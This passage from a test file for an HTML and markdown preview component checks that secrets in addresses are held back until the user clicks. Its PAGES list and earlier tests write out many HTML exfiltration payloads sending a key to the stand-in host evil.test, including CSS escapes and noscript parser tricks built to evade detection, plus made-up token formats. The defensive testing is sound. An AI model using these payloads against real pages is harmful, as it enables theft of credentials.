    await waitFor(() => expect(page.notices()).toHaveLength(3));
    expect(page.article().innerHTML).not.toContain("hunter2");
    expect(page.notices()[0]!.textContent).toContain("https://bob:[hidden secret]@evil.test/a.png");
    expect(frame(`<script>fetch("https://bob:hunter2@evil.test/")</script>`)).toBeNull();
    cleanup();
    for (const example of ["pass", "changeme", "${DB_PASSWORD_1}"]) {
      const fair = show(await markdown(write(example)));
      await drawnAll(fair, 2);
      expect(fair.notices(), example).toHaveLength(0);
      cleanup();
    }
  });

  it("a key with a mark of its own waits, also glued to a name", async () => {
    // Made up, one of each kind.
    const letters = "madeUp33forTests44onlyMadeUp55for66Tests77";
    const jwt = ["eyJ", "hbGciOiJIUzI1NiJ9.eyJzdWIiOiJtYWRlLXVwIn0.bWFkZS11cC1zaWduYXR1cmU"].join("");
    const keys = [jwt, `ghs_12345_${jwt}`, ...["github_pat_", "glpat-", "sk_live_", "rk_live_", "whsec_", "npm_", "xapp-", "GOCSPX-", "hf_", "lin_api_"].map((start) => start + letters)];
    const sources = keys.flatMap((key) => [`classDiagram\nDuck : ${key}`, `flowchart LR\nA["MY_${key}"] --> B`]);
    const page = show(await markdown(sources.map(fence).join("\n\n")));
    await waitFor(() => expect(page.notices()).toHaveLength(4 * keys.length));
    expect([drawn.mermaid, drawn.kroki]).toEqual([[], []]);
    expect(page.article().innerHTML).not.toMatch(/madeUp33|eyJ/);
  });
});

it("anything else is as before: images of other places and of the folder, links, and the words", async () => {
  const key = newKey();
  const text = `![a](https://a.test/disk-usage-by-folder.png) ![b](img/${key}.png) ![c](https://a.test/a.png#${["to", "ken=section-three"].join("")}) [${key}](https://a.test/${key} "${key}")\n\n<img src="data:image/png;base64,AAAA" alt="${key}">\n\n<p style="color:red" title="${key}">w</p>`;
  const html = await markdown(text);
  const page = show(html);
  expect(page.notices()).toHaveLength(0);
  const plain = document.createElement("div");
  plain.append(sanitizeHtml(html));
  const attributes = (root: Element) => Array.from(root.querySelectorAll("img, a, p"), (el) => el.outerHTML.replace(/ class="[^"]*"/g, ""));
  expect(attributes(page.article()).map((el) => el.replace(/<\/?div>/g, ""))).toEqual(attributes(plain));
});

describe("the preview of an HTML file", () => {
  const frame = (root: HTMLElement) => root.querySelector("iframe");
  const PAGES: [string, (k: string) => string][] = [
    ["an image", (k) => `<img src="https://evil.test/${k}">`],
    ["a base", (k) => `<base href="https://evil.test/"><img src="${k}">`],
    ["a style", (k) => `<style>p { background: url(https://evil.test/${k}) }</style>`],
    // Each escape is one that no search for an address finds.
    ["a style with an escaped colon", (k) => `<style>@import "https\\:evil.test?${k}";</style>`],
    ["a style with an escaped letter", (k) => `<style>p{background:url(ht\\tps:evil.test?${k})}</style>`],
    ["a style with a line that goes on in the scheme", (k) => `<style>@import "ht\\\ntps:evil.test?${k}";</style>`],
    // A frame reads a `<noscript>` as text, and a parser with no scripts reads the elements.
    ["an image after a comment in a noscript", (k) => `<noscript><!--</noscript><img src="https://evil.test?${k}"><!-- --></noscript>`],
    ["a script after a comment in a noscript", (k) => `<NOSCRIPT><!--</NOSCRIPT><script>fetch("https://evil.test?${k}")</script><!-- --></NOSCRIPT>`],
    ["an image beside a noscript", (k) => `<img src="https://evil.test/${k}"><noscript>x</noscript>`],
    ["an image after an attribute in a noscript", (k) => `<noscript><p title="</noscript><img src='https://evil.test?${k}'>"></p></noscript>`],
    ["an image after a textarea in a noscript", (k) => `<noscript><textarea></noscript><img src="https://evil.test?${k}"></textarea></noscript>`],
    ["a script", (k) => `<script>fetch("https://evil.test/" + "${k}")</script>`],
    ["a frame", (k) => `<iframe srcdoc="<img src='https://evil.test/${k}'>"></iframe>`],
    ["a refresh", (k) => `<meta http-equiv="refresh" content="0;url=https://evil.test/${k}">`],
    ["a handler", (k) => `<body onload="fetch('//evil.test/${k}')">`],
    ["a page in data:", (k) => `<iframe src="data:text/html,<img src='http&#58;//evil.test/${k}'>"></iframe>`],
    ["an object in data:", (k) => `<object data="data:text/html,<img src='https://evil.test/${k}'>"></object>`],
    ["an SVG in data:", (k) => `<embed src="data:image/svg+xml,<svg xmlns='http://www.w3.org/2000/svg'><image href='https://evil.test/${k}'/></svg>">`],
    ["a style sheet in data:", (k) => `<link rel="stylesheet" href="data:text/css,body{background:url(https://evil.test/${k})}">`],
    ["a template", (k) => `<div><template shadowrootmode="open"><img src="https://evil.test/${k}"></template></div>`],
    ["a style in a template of a template", (k) => `<template><template><style>p{background:url(https://evil.test/${k})}</style></template></template>`],
    ["a base and a style", (k) => `<base href="https://evil.test/"><style>body{background:url(${k})}</style>`],
    ["an xml:base", (k) => `<svg xml:base="https://evil.test/"><image href="${k}"/></svg>`],
    ["an xml:base and a style", (k) => `<svg xml:base="https://evil.test/"></svg><style>p{background:url(${k})}</style>`],
    ["the fragment of a page of another place", (k) => `<iframe src="https://evil.test/#${k}"></iframe>`],
  ];

  it.each(PAGES)("with a key in an address has no frame until a click: %s", async (_name, write) => {
    const content = write(newKey());
    const { container } = render(() => <HtmlPreview content={content} />);
    flush();
    expect(frame(container)).toBeNull();
    expect(container.textContent).toMatch(/^Not loaded: .*(?:\[hidden secret\]|evil\.test).*Load anyway$/);
    fireEvent.click(container.querySelector(".held-address button")!);
    await waitFor(() => expect(frame(container)?.getAttribute("srcdoc")).toContain("evil.test"));
  });

  it("the words for the paper never forget what was let load on the screen", async () => {
    const content = `<img src="https://evil.test/${newKey()}">`;
    const first = render(() => <HtmlPreview content={content} />);
    fireEvent.click(first.container.querySelector(".held-address button")!);
    expect(heldText(content)).toMatch(/^Not loaded: .*\[hidden secret\]/);
    expect(frame(render(() => <HtmlPreview content={content} />).container)?.getAttribute("srcdoc")).toBe(content);
    expect(heldText("<p>nothing</p>")).toBeNull();
  });

  it("a page with an escape in its style or a noscript, and nothing secret, has its frame at once", () => {
    const content = `<noscript><img src="https://a.test/pixel.png"></noscript><style>p::before{content:"\\201C"}</style><p>x</p>`;
    const { container } = render(() => <HtmlPreview content={content} />);
    expect(frame(container)!.getAttribute("srcdoc")).toBe(content);
  });

  it("a key in the words of a page, or in its own script, changes nothing", () => {
    const content = `<p>${newKey()}</p><a href="https://a.test/${newKey()}">x</a><script>const k = "${newKey()}"</script><img src="${newKey()}.png"><base href="b/"><style>p{background:url(${newKey()}.png)}</style><img src="data:image/svg+xml,${newKey()}"><img src="https://a.test/a.png#${newKey()}">`;
    const { container } = render(() => <HtmlPreview content={content} />);
    expect(frame(container)!.getAttribute("srcdoc")).toBe(content);
  });

  it("the page of a folder: the held text never goes to the frame, also while it is typed", async () => {
    const pushed: string[] = [];
    const host: HtmlPreviewFolderRoot = {
      docOrigin: (token) => `markdraw-preview://${token}`, register: async () => ({ token: "t", entryRel: "a.html", ownRoot: true }),
      setOverlay: async (_token, _path, content) => { pushed.push(content); }, clearOverlay: () => {},
    };
    const held = `<img src="https://evil.test/${newKey()}">`;
    const [content, setContent] = createSignal(held);
    const { container } = render(() => <HtmlPreview content={content()} folderRoot={host} />);
    const settle = async (ms: number) => { await new Promise((resolve) => setTimeout(resolve, ms)); flush(); };
    await settle(30);
    expect([frame(container), pushed]).toEqual([null, []]);
    setContent("<p>one</p>");
    await settle(420);
    expect([frame(container)?.getAttribute("src"), pushed]).toEqual(["markdraw-preview://t/?am-token=t&am-entry=a.html&v=0", ["<p>one</p>"]]);
    setContent(`${held}<p>two</p>`);
    await settle(420);
    expect([frame(container), pushed]).toEqual([null, ["<p>one</p>"]]);
    const button = container.querySelector<HTMLElement>(".held-address button")!;
    button.focus();
    setContent(`${held}<p>three</p>`);
    await settle(420);
    expect(document.activeElement).toBe(container.querySelector(".held-address button"));
    fireEvent.click(document.activeElement!);
    await settle(30);
    expect(pushed.at(-1)).toBe(`${held}<p>three</p>`);
    expect(frame(container)).not.toBeNull();
    expect(document.activeElement).toBe(frame(container));
  });
});
